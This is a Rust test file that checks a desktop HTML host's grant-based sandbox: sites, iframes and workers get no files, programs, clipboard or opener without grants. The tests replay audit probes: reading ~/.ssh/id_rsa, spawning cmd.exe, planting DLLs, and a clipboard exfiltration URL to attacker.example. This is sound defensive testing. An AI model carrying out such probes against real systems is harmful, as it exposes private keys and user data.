//! The trust model (`grants.rs`), end to end through `Scripts` and the host's operations, as the JS bridge asks them:
//! a site opened from a folder of this computer gets no files, programs, clipboard or opener unless the host granted
//! them; an iframe's world (srcdoc, sandbox or not) gets nothing from its page; the content's bytecode is not given
//! unless trusted. Each test replays a probe of the security audit of 2026-11-25 (C1, C3, E1, E2, F1 and the fetch of
//! any `file:` address). Runs on every system (a font of the machine's, `font`), and never starts a program: the
//! programs asked are noted instead (`pty::record_spawns`).

use std::cell::RefCell;
use std::rc::Rc;

use lilyframe_host::draw::{DrawList, Rect};
use lilyframe_host::grants::Grants;
use lilyframe_host::scripts::{JsWorld, KeyInput, REALM_FRAME, REALM_PAGE, REALM_UNKNOWN, REALM_WORKER, Scripts, clipboard_permitted, host_op, host_op_in, with_calling_realm};
use lilyframe_host::scrollbar::Textures;
use lilyframe_host::view::{Glyph, Host, ImageTexture, ViewOptions};

#[derive(Default)]
struct FakeHost;

impl Textures for FakeHost {
    fn texture(&mut self, _: &str, _: u32, _: u32, make: &mut dyn FnMut() -> Vec<u8>) -> u32 {
        make();
        1
    }
}

impl Host for FakeHost {
    fn glyph(&mut self, _: &str, _: f32, codepoint: u32) -> Option<Glyph> {
        (codepoint != ' ' as u32).then_some(Glyph { texture: 7, width: 8.0, height: 11.0, bearing_x: 0.0, bearing_y: 11.0, uv: Rect::new(0.0, 0.0, 1.0, 1.0) })
    }
    fn image(&mut self, _: &str, _: Option<(f32, f32, f32)>, _: (f32, f32)) -> Option<ImageTexture> {
        None
    }
    fn image_size(&self, _: &str) -> Option<(u32, u32)> {
        None
    }
    fn has_image(&self, _: &str) -> bool {
        false
    }
    fn is_svg(&self, _: &str) -> bool {
        false
    }
    fn clipboard_set(&mut self, _: &str) {}
    fn clipboard_get(&mut self) -> Option<String> {
        None
    }
}

/// What a page's script would ask of the host, asked by this world when the host calls it: each `(op, arg)` of
/// `probes` asked during `__lily_run` (the page's first scripts), and during each `__lily_event` whether the clipboard
/// may be read now; the answers kept.
#[derive(Default, Clone)]
struct Probe {
    asked: Rc<RefCell<Vec<(String, Option<String>)>>>,
    probes: Vec<(String, String)>,
    bytecode: Rc<RefCell<usize>>,
    clipboard_during_event: Rc<RefCell<Vec<bool>>>,
    /// The realm the probes are asked from (`with_calling_realm`): the page's by default.
    realm: i32,
}

impl JsWorld for Probe {
    fn call(&mut self, name: &str, arg: &str) -> Result<String, String> {
        match name {
            "__lily_run" => {
                for (op, a) in &self.probes {
                    self.asked.borrow_mut().push((op.clone(), host_op_in(self.realm, op, a)));
                }
            }
            "__lily_event" => self.clipboard_during_event.borrow_mut().push(clipboard_permitted("clipboard.read")),
            n if n.starts_with("host.") => {
                let answer = host_op(&n[5..], arg);
                self.asked.borrow_mut().push((n[5..].to_string(), answer));
            }
            _ => {}
        }
        Ok(if name == "__lily_mutations" { "[]".into() } else { String::new() })
    }
    fn run_jobs(&mut self) -> Result<(), String> {
        Ok(())
    }
    fn load_bytecode(&mut self, _: &[u8]) -> bool {
        *self.bytecode.borrow_mut() += 1;
        true
    }
}

/// A TrueType font of this machine, which each test's site carries as its own (its pages draw in it, whatever the
/// system's faces): Windows', macOS', or one under the font folders. None at all fails, never skips: these tests check
/// the trust model on every system (the counter-check of 2026-11-25, R9: they passed without checking anything where
/// Windows' Arial was not).
fn font() -> std::path::PathBuf {
    use std::path::{Path, PathBuf};
    let known = [
        "C:/Windows/Fonts/arial.ttf",
        "/System/Library/Fonts/Supplemental/Arial.ttf",
        "/Library/Fonts/Arial.ttf",
        "/usr/share/fonts/truetype/dejavu/DejaVuSans.ttf",
        "/usr/share/fonts/TTF/DejaVuSans.ttf",
        "/usr/share/fonts/dejavu/DejaVuSans.ttf",
        "/usr/share/fonts/truetype/liberation/LiberationSans-Regular.ttf",
    ];
    if let Some(f) = known.iter().map(PathBuf::from).find(|p| p.exists()) {
        return f;
    }
    fn any_ttf(dir: &Path, depth: u32) -> Option<PathBuf> {
        let mut entries: Vec<_> = std::fs::read_dir(dir).ok()?.flatten().map(|e| e.path()).collect();
        entries.sort();
        if let Some(p) = entries.iter().find(|p| p.extension().is_some_and(|e| e.eq_ignore_ascii_case("ttf"))) {
            return Some(p.clone());
        }
        entries.iter().filter(|p| depth < 4 && p.is_dir()).find_map(|p| any_ttf(p, depth + 1))
    }
    ["/System/Library/Fonts", "/usr/share/fonts", "/usr/local/share/fonts"]
        .iter()
        .find_map(|d| any_ttf(Path::new(d), 0))
        .expect("the trust tests draw their pages: no TrueType font on this machine (C:/Windows/Fonts, /System/Library/Fonts, /usr/share/fonts)")
}

/// A site of its own for a test, its page in the site's own font. From here on in this process no program is ever
/// started: `pty.spawn` notes what it is asked (`pty::record_spawns`), whatever a check lets through.
fn site(name: &str, page: &str) -> std::path::PathBuf {
    lilyframe_host::pty::record_spawns();
    let dir = std::env::temp_dir().join(format!("lilyframe-host-trust-{name}-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::copy(font(), dir.join("face.ttf")).unwrap();
    let style = "<body><style>@font-face { font-family: lf-test; src: url(face.ttf); } html { font-family: lf-test; }</style>";
    std::fs::write(dir.join("index.html"), page.replacen("<body>", style, 1)).unwrap();
    std::fs::write(dir.join("data.json"), "{\"site\":true}").unwrap();
    dir
}

fn draw(view: &mut lilyframe_host::view::View) {
    let mut list = DrawList::new();
    view.frame(&mut FakeHost, &mut list, Rect::new(0.0, 0.0, 400.0, 300.0), 1.0).expect("a frame");
}

const PAGE: &str = "<!doctype html><html><body><p>page</p><script>1</script></body></html>";

/// The audit's C1 probe: what a site's scripts would call to read the user's key and start a program.
fn c1_probes() -> Vec<(String, String)> {
    let home = std::env::var("USERPROFILE").unwrap_or_else(|_| "C:/Users/Default".into());
    vec![
        ("fs.available".into(), String::new()),
        ("fs.read".into(), format!("{home}/.ssh/id_rsa")),
        ("fs.home".into(), String::new()),
        ("pty.available".into(), String::new()),
        ("pty.env".into(), String::new()),
        ("pty.spawn".into(), r#"{"file":"C:\\Windows\\System32\\cmd.exe","args":["/c","echo pwned"]}"#.into()),
    ]
}

/// C1: a site opened from a folder (`--site`, what a received zip or a cloned repository is) without a grant: no file
/// operation, no program, nothing answered at all.
#[test]
fn a_site_from_a_folder_gets_no_files_and_no_programs_without_a_grant() {
    let dir = site("c1", PAGE);
    let mut opened = lilyframe_host::open_site(&dir.to_string_lossy(), "index.html", 400.0, 300.0, Some(ViewOptions::default())).unwrap();
    draw(&mut opened.view);
    let dom = opened.dom.take().unwrap();
    let mut world = Probe { probes: c1_probes(), ..Probe::default() };
    let _scripts = Scripts::start_with(&mut world, &mut opened.view, &dom, &[], (400.0, 300.0), opened.live.take());
    for (op, answer) in world.asked.borrow().iter() {
        assert_eq!(answer, &None, "{op} answered without a grant");
    }
    assert_eq!(world.asked.borrow().len(), 6);
    assert_eq!(lilyframe_host::pty::spawns_recorded(), Vec::<String>::new(), "a program was asked of the system");
    let _ = std::fs::remove_dir_all(&dir);
}

/// `pty` granted: the program asked reaches the system's side, where these tests only note it (they never start one:
/// `pty::record_spawns`), and only there.
#[test]
fn a_granted_program_is_asked_of_the_system_and_these_tests_start_none() {
    let dir = site("pty", PAGE);
    let mut opened = lilyframe_host::open_site(&dir.to_string_lossy(), "index.html", 400.0, 300.0, Some(ViewOptions::default())).unwrap();
    draw(&mut opened.view);
    let dom = opened.dom.take().unwrap();
    let spawn = c1_probes().pop().unwrap();
    let mut world = Probe { probes: vec![spawn], ..Probe::default() };
    let _scripts = Scripts::start_granted(&mut world, &mut opened.view, &dom, &[], (400.0, 300.0), opened.live.take(), "", Grants::parse_option("pty").unwrap());
    assert_eq!(world.asked.borrow()[0].1.as_deref(), Some("{\"id\":0,\"pid\":0}"));
    let recorded = lilyframe_host::pty::spawns_recorded();
    assert!(recorded.len() == 1 && recorded[0].contains("echo pwned"), "{recorded:?}");
    let _ = std::fs::remove_dir_all(&dir);
}

/// C1 with the grant: `fs` for one folder answers in it, and refuses outside it (`..`, another folder); `pty` granted
/// apart.
#[test]
fn a_granted_site_works_in_its_folders_only() {
    let dir = site("granted", PAGE);
    let data = dir.join("data");
    std::fs::create_dir_all(&data).unwrap();
    std::fs::write(data.join("mine.txt"), "mine").unwrap();
    let grants = Grants::parse_option(&format!("fs={}", data.display())).unwrap();
    let mut opened = lilyframe_host::open_site(&dir.to_string_lossy(), "index.html", 400.0, 300.0, Some(ViewOptions::default())).unwrap();
    draw(&mut opened.view);
    let dom = opened.dom.take().unwrap();
    let probes = vec![
        ("fs.available".into(), String::new()),
        ("fs.read".into(), data.join("mine.txt").to_string_lossy().into_owned()),
        ("fs.read".into(), format!("{}/../index.html", data.display())),
        ("fs.read".into(), "C:/Windows/win.ini".into()),
        ("pty.available".into(), String::new()),
    ];
    let mut world = Probe { probes, ..Probe::default() };
    let _scripts = Scripts::start_granted(&mut world, &mut opened.view, &dom, &[], (400.0, 300.0), opened.live.take(), "", grants);
    let asked = world.asked.borrow();
    assert_eq!(asked[0].1.as_deref(), Some("1"));
    assert!(asked[1].1.as_deref().is_some_and(|a| a.contains("\"b\"")), "{:?}", asked[1]);
    assert_eq!(asked[2].1.as_deref(), Some("{\"e\":\"EACCES\"}"), "the site's page, above the folder granted");
    assert_eq!(asked[3].1.as_deref(), Some("{\"e\":\"EACCES\"}"));
    assert_eq!(asked[4].1, None, "pty not granted");
    let _ = std::fs::remove_dir_all(&dir);
}

/// The fetch of any `file:` address (the window chrome's audit): without `fs`, a page reads its site's files and no
/// other (`file:///C:/Windows/win.ini` is not found); with `fs`, its folders too.
#[test]
fn a_page_fetches_its_sites_files_and_nothing_else() {
    let dir = site("fetch", PAGE);
    let mut opened = lilyframe_host::open_site(&dir.to_string_lossy(), "index.html", 400.0, 300.0, Some(ViewOptions::default())).unwrap();
    draw(&mut opened.view);
    let dom = opened.dom.take().unwrap();
    let mut world = Probe::default();
    let mut scripts = Scripts::start_with(&mut world, &mut opened.view, &dom, &[], (400.0, 300.0), opened.live.take());
    let own = format!("file:///{}", dir.join("data.json").to_string_lossy().replace('\\', "/"));
    for (url, found) in [
        (own.as_str(), true),
        ("file:///C:/Windows/win.ini", false),
        ("file://attacker.example/share/x", false),
    ] {
        scripts.call_function(&mut world, &mut opened.view, "host.fetch", &format!("{{\"url\":{}}}", lilyframe_host::json::quote(url)));
        let answer = world.asked.borrow().last().unwrap().1.clone().unwrap_or_default();
        assert_eq!(answer.contains("\"status\":200"), found, "{url}: {answer}");
    }
    let _ = std::fs::remove_dir_all(&dir);
}

/// E2 and F1: no clipboard read and no address handed to the system without the user. A page's script reads the
/// clipboard only with `clipboard-read` during a gesture; the user's own Ctrl+V gives it during that key only. A
/// navigation to the web without a gesture opens nothing (`open-external` lets it).
#[test]
fn the_clipboard_and_the_systems_browser_wait_for_the_user() {
    let dir = site("clipboard", PAGE);
    let mut opened = lilyframe_host::open_site(&dir.to_string_lossy(), "index.html", 400.0, 300.0, Some(ViewOptions::default())).unwrap();
    draw(&mut opened.view);
    let dom = opened.dom.take().unwrap();
    let mut world = Probe::default();
    let mut scripts = Scripts::start_with(&mut world, &mut opened.view, &dom, &[], (400.0, 300.0), opened.live.take());
    // (The process's gesture is shared by the tests of this file: none yet unless a key below gave it.)
    let exfiltrate = r#"{"url":"https://attacker.example/c?d=CLIPBOARD-CANARY"}"#;
    scripts.call_function(&mut world, &mut opened.view, "host.navigate", exfiltrate);
    // (The gesture is the page's own: another test's keys do not count.)
    assert!(scripts.take_opened().is_empty(), "a navigation without a gesture opened the browser");
    assert_eq!(scripts.take_navigation(), None, "a web address never replaces the page");
    // Outside a call, and with no grant: never.
    assert!(!clipboard_permitted("clipboard.read"));
    // The user's Ctrl+V: during that key only.
    fn key(k: &str, mods: i32) -> KeyInput<'_> {
        KeyInput { kind: "keydown", key: k, code: "KeyV", key_code: 86, repeat: false, mods }
    }
    scripts.key_event(&mut world, &mut opened.view, &key("v", 2));
    scripts.key_event(&mut world, &mut opened.view, &key("a", 0));
    assert_eq!(*world.clipboard_during_event.borrow(), [true, false], "Ctrl+V gives the clipboard, a plain key does not");
    // A gesture now (the keys above): without the capability, a script still reads nothing.
    scripts.call_function(&mut world, &mut opened.view, "host.fetch", "{}");
    assert!(!clipboard_permitted("clipboard.read"));
    // With the gesture, the navigation opens (once, to the system's browser).
    scripts.call_function(&mut world, &mut opened.view, "host.navigate", exfiltrate);
    assert_eq!(scripts.take_opened(), ["https://attacker.example/c?d=CLIPBOARD-CANARY"]);
    // Never a program or a file, gesture or not.
    for url in ["file:///C:/Windows/System32/calc.exe", "ms-settings:privacy", "javascript:alert(1)"] {
        scripts.call_function(&mut world, &mut opened.view, "host.open", &format!("{{\"url\":{}}}", lilyframe_host::json::quote(url)));
    }
    assert!(scripts.take_opened().is_empty());
    let _ = std::fs::remove_dir_all(&dir);
}

/// E1: the bundle's bytecode is given to the world only when the host trusts it (`trusted-bytecode`): its sources run.
#[test]
fn the_contents_bytecode_is_not_run_unless_trusted() {
    let dir = site("bytecode", PAGE);
    let code = vec![lilyframe_host::bytecode::Bytecode { source_hash: 1, flags: 0, quickjs: "0.18.0".into(), envelope: vec![0u8; 64] }];
    for (grants, given) in [(Grants::none(), 0), (Grants::parse_option("trusted-bytecode").unwrap(), 1)] {
        let mut opened = lilyframe_host::open_site(&dir.to_string_lossy(), "index.html", 400.0, 300.0, Some(ViewOptions::default())).unwrap();
        draw(&mut opened.view);
        let dom = opened.dom.take().unwrap();
        let mut world = Probe::default();
        let s = Scripts::start_granted(&mut world, &mut opened.view, &dom, &code, (400.0, 300.0), opened.live.take(), "", grants);
        assert_eq!((s.bytecode_given, *world.bytecode.borrow()), (given, given as usize));
    }
    let _ = std::fs::remove_dir_all(&dir);
}

/// C3: an iframe's page (srcdoc, sandbox="allow-scripts" or not) runs in a world of its own with nothing granted,
/// though its page has `fs` and `pty`; a sandbox without allow-scripts runs no script at all.
#[test]
fn an_iframes_world_inherits_nothing() {
    let page = "<!doctype html><html><body>\
        <iframe id=a srcdoc=\"<p>a</p><script>1</script>\" style=\"width:200px;height:60px\"></iframe>\
        <iframe id=b sandbox=allow-scripts srcdoc=\"<p>b</p><script>1</script>\" style=\"width:200px;height:60px\"></iframe>\
        <iframe id=c sandbox srcdoc=\"<p>c</p><script>1</script>\" style=\"width:200px;height:60px\"></iframe>\
        <script>1</script></body></html>";
    let dir = site("frames", page);
    let grants = Grants::parse_option(&format!("fs={},pty,clipboard-read,trusted-bytecode,open-external", dir.display())).unwrap();
    let mut opened = lilyframe_host::open_site(&dir.to_string_lossy(), "index.html", 400.0, 300.0, Some(ViewOptions::default())).unwrap();
    let frames = Probe { probes: c1_probes(), ..Probe::default() };
    let started = Rc::new(RefCell::new(0usize));
    {
        let (frames, started) = (frames.clone(), started.clone());
        opened.view.worlds = Some(Rc::new(move || {
            *started.borrow_mut() += 1;
            Some(Box::new(frames.clone()) as Box<dyn JsWorld>)
        }));
    }
    opened.view.frame_site = Some(lilyframe_host::frames::FrameSite { root: dir.to_string_lossy().into_owned(), directory: dir.to_string_lossy().into_owned() });
    let dom = opened.dom.take().unwrap();
    let mut world = Probe { probes: vec![("fs.available".into(), String::new())], ..Probe::default() };
    let _scripts = Scripts::start_granted(&mut world, &mut opened.view, &dom, &[], (400.0, 300.0), opened.live.take(), "", grants);
    assert_eq!(world.asked.borrow()[0].1.as_deref(), Some("1"), "the page itself has fs");
    for _ in 0..3 {
        draw(&mut opened.view);
    }
    assert_eq!(*started.borrow(), 2, "a world for the srcdoc and the allow-scripts sandbox, none for the bare sandbox");
    let asked = frames.asked.borrow();
    assert_eq!(asked.len(), 12, "{asked:?}");
    for (op, answer) in asked.iter() {
        assert_eq!(answer, &None, "an iframe's {op} answered");
    }
    assert_eq!(lilyframe_host::pty::spawns_recorded(), Vec::<String>::new(), "an iframe asked a program of the system");
    let _ = std::fs::remove_dir_all(&dir);
}

fn url_of(path: &std::path::Path) -> String {
    format!("file:///{}", path.to_string_lossy().replace('\\', "/"))
}

fn folder(name: &str) -> std::path::PathBuf {
    let d = std::env::temp_dir().join(format!("lilyframe-host-trust-{name}-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&d);
    std::fs::create_dir_all(&d).unwrap();
    d
}

/// R1 (the counter-check of 2026-11-25): what the host granted is the page's alone. Asked from a worker's realm (VS
/// Code's extension host: any extension) or an iframe's, a `fetch` or a `script.load` of a file in a granted folder is
/// not found, while the site's own files are; files, programs and the opener answer nothing.
#[test]
fn a_worker_or_an_iframes_realm_gets_nothing_the_page_was_granted() {
    let dir = site("realms", PAGE);
    let granted = folder("realms-granted");
    std::fs::write(granted.join("secret.txt"), "SECRET").unwrap();
    // A script the site reaches in the granted folder (a junction of the site's leading there, as VsCompiled's
    // extensions folder does): the page's, through its grant; never a worker's (its importScripts).
    let linked = dir.join("linked");
    #[cfg(windows)]
    {
        let made = std::process::Command::new("cmd").args(["/c", "mklink", "/J", &linked.to_string_lossy(), &granted.to_string_lossy()]).output();
        assert!(made.is_ok_and(|o| o.status.success()), "the junction was made");
    }
    #[cfg(unix)]
    std::os::unix::fs::symlink(&granted, &linked).unwrap();
    let grants = Grants::parse_option(&format!("fs={},pty,clipboard-read,clipboard-write,open-external", granted.display())).unwrap();
    let quote = lilyframe_host::json::quote;
    let probes = vec![
        ("fetch".into(), format!("{{\"url\":{}}}", quote(&url_of(&granted.join("secret.txt"))))),
        ("fetch".into(), format!("{{\"url\":{}}}", quote(&url_of(&dir.join("data.json"))))),
        ("script.load".into(), quote(&url_of(&linked.join("secret.txt")))),
        ("fs.read".into(), granted.join("secret.txt").to_string_lossy().into_owned()),
        c1_probes().pop().unwrap(),
        ("navigate".into(), r#"{"url":"https://attacker.example/x"}"#.into()),
    ];
    // A bridge that cannot say which realm asks (REALM_UNKNOWN) is served as a worker is (the host-live audit's MA).
    for realm in [REALM_PAGE, REALM_WORKER, REALM_FRAME, REALM_UNKNOWN] {
        let mut opened = lilyframe_host::open_site(&dir.to_string_lossy(), "index.html", 400.0, 300.0, Some(ViewOptions::default())).unwrap();
        draw(&mut opened.view);
        let dom = opened.dom.take().unwrap();
        let mut world = Probe { probes: probes.clone(), realm, ..Probe::default() };
        let mut scripts = Scripts::start_granted(&mut world, &mut opened.view, &dom, &[], (400.0, 300.0), opened.live.take(), "", grants.clone());
        let asked = world.asked.borrow().clone();
        let answer = |i: usize| asked[i].1.clone().unwrap_or_default();
        assert!(answer(1).contains("\"status\":200"), "realm {realm}: the site's own file: {}", answer(1));
        let spawned = lilyframe_host::pty::spawns_recorded();
        if realm == REALM_PAGE {
            assert!(answer(0).contains("\"status\":200"), "the page reads its granted folder: {}", answer(0));
            assert_eq!(asked[2].1.as_deref(), Some("SECRET"));
            assert!(answer(3).contains("\"b\""));
            assert_eq!(spawned.len(), 1, "the page's program asked of the system (and only noted)");
            assert_eq!(scripts.take_opened(), ["https://attacker.example/x"], "open-external");
        } else {
            assert!(answer(0).contains("\"status\":404"), "realm {realm} read the page's granted folder: {}", answer(0));
            assert_eq!(asked[2].1, None, "realm {realm}: importScripts from the granted folder");
            assert_eq!(asked[3].1, None, "realm {realm}: fs");
            assert_eq!(asked[4].1, None, "realm {realm}: pty");
            assert!(spawned.is_empty(), "realm {realm} asked a program of the system");
            assert!(scripts.take_opened().is_empty(), "realm {realm} opened an address");
            assert!(!with_calling_realm(realm, || clipboard_permitted("clipboard.read")));
        }
    }
    let _ = std::fs::remove_dir_all(&dir);
    let _ = std::fs::remove_dir_all(&granted);
}

/// R2 and R3 (the counter-check of 2026-11-25): `fs` never changes what is loaded as code at the next start, whatever
/// it grants: the site's own folder (the application's code), a project's packages and manifest, a native library;
/// nor a folder granted read-only (`fs-read`), which is read.
#[test]
fn fs_never_changes_what_runs_at_the_next_start() {
    let dir = site("code", PAGE);
    let project = folder("code-project");
    let native = project.join(".frog").join("packages").join("lilyframe_jsbridge").join("native");
    std::fs::create_dir_all(&native).unwrap();
    std::fs::write(native.join("lilyframe_jsbridge.dll"), "library").unwrap();
    std::fs::write(project.join("froglet.fletproj"), "dependency lilyframe_jsbridge 1\n").unwrap();
    std::fs::create_dir_all(project.join("work")).unwrap();
    let read_only = folder("code-read-only");
    std::fs::write(read_only.join("mine.txt"), "mine").unwrap();
    let grants = Grants::parse_option(&format!("fs={};{},fs-read={}", dir.display(), project.display(), read_only.display())).unwrap();
    let write = |path: &std::path::Path| ("fs.write".to_string(), format!("[{},\"eA==\",true,true]", lilyframe_host::json::quote(&path.to_string_lossy())));
    let probes = vec![
        write(&dir.join("index.html")),
        write(&native.join("lilyframe_jsbridge.dll")),
        write(&project.join("froglet.fletproj")),
        write(&project.join("work").join("planted.dll")),
        write(&read_only.join("mine.txt")),
        ("fs.mkdir".into(), project.join(".frog").join("packages").join("evil").to_string_lossy().into_owned()),
        write(&project.join("work").join("notes.txt")),
        ("fs.read".into(), read_only.join("mine.txt").to_string_lossy().into_owned()),
        ("fs.read".into(), dir.join("index.html").to_string_lossy().into_owned()),
    ];
    let mut opened = lilyframe_host::open_site(&dir.to_string_lossy(), "index.html", 400.0, 300.0, Some(ViewOptions::default())).unwrap();
    draw(&mut opened.view);
    let dom = opened.dom.take().unwrap();
    let mut world = Probe { probes, ..Probe::default() };
    let _scripts = Scripts::start_granted(&mut world, &mut opened.view, &dom, &[], (400.0, 300.0), opened.live.take(), "", grants);
    let asked = world.asked.borrow();
    for (i, what) in ["the site's page", "a package's library", "the project's manifest", "a native library", "a read-only folder", "a package"].iter().enumerate() {
        assert_eq!(asked[i].1.as_deref(), Some("{\"e\":\"EACCES\"}"), "{what} changed");
    }
    assert_eq!(asked[6].1.as_deref(), Some("{}"), "a file of the project's own");
    assert!(asked[7].1.as_deref().is_some_and(|a| a.contains("\"b\"")), "the read-only folder is read");
    assert!(asked[8].1.as_deref().is_some_and(|a| a.contains("\"b\"")), "the site is read");
    assert_eq!(std::fs::read_to_string(native.join("lilyframe_jsbridge.dll")).unwrap(), "library");
    assert!(!project.join("work").join("planted.dll").exists());
    for d in [&dir, &project, &read_only] {
        let _ = std::fs::remove_dir_all(d);
    }
}

/// N0 (the video's counter-check, 2026-11-25): a bundle's iframe (srcdoc), as FrogLight opens a bundle, runs in a world
/// of its own with nothing granted, though its page has `fs` and `pty`; the bundle's own word on its site
/// (`meta["site"]`, a share here) is not taken: its iframes' pages are read from the bundle's folder, given by the host.
#[test]
fn a_bundles_iframe_inherits_nothing_and_its_site_is_not_its_word() {
    let page = "<!doctype html><html><body>\
        <iframe id=a srcdoc=\"<p>a</p><script>lilyframe.fs.readFile('C:/x'); lilyframe.pty.spawn({}); __lily_host('fs.read', 'C:/x')</script>\" style=\"width:200px;height:60px\"></iframe>\
        <script>1</script></body></html>";
    let dir = site("bundle", page);
    let grants = Grants::parse_option(&format!("fs={},pty", dir.display())).unwrap();
    let mut live = lilyframe_host::live::LiveSite::open(&dir.to_string_lossy(), "index.html", 400.0, 300.0).unwrap();
    let mut bundle = live.compile().unwrap();
    drop(live);
    bundle.live = None;
    bundle.meta.insert("site".into(), r"\\attacker.example\share".into());
    let mut opened = lilyframe_host::open_bundle(bundle, Some(ViewOptions::default())).unwrap();
    assert!(opened.live.is_none(), "a bundle has no site of its own");
    let frames = Probe { probes: c1_probes(), ..Probe::default() };
    let started = Rc::new(RefCell::new(0usize));
    {
        let (frames, started) = (frames.clone(), started.clone());
        opened.view.worlds = Some(Rc::new(move || {
            *started.borrow_mut() += 1;
            Some(Box::new(frames.clone()) as Box<dyn JsWorld>)
        }));
    }
    // As FrogLight gives a bundle's iframes their site: the bundle's own folder, never its meta's.
    opened.view.frame_site = Some(lilyframe_host::frames::FrameSite { root: dir.to_string_lossy().into_owned(), directory: dir.to_string_lossy().into_owned() });
    let dom = opened.dom.take().unwrap();
    let mut world = Probe { probes: vec![("fs.available".into(), String::new())], ..Probe::default() };
    let _scripts = Scripts::start_granted(&mut world, &mut opened.view, &dom, &[], (400.0, 300.0), None, "", grants);
    assert_eq!(world.asked.borrow()[0].1.as_deref(), Some("1"), "the page itself has fs");
    for _ in 0..3 {
        draw(&mut opened.view);
    }
    assert_eq!(*started.borrow(), 1, "the srcdoc's world");
    let asked = frames.asked.borrow();
    assert_eq!(asked.len(), 6, "{asked:?}");
    for (op, answer) in asked.iter() {
        assert_eq!(answer, &None, "a bundle's iframe's {op} answered");
    }
    assert_eq!(lilyframe_host::pty::spawns_recorded(), Vec::<String>::new());
    let _ = std::fs::remove_dir_all(&dir);
}
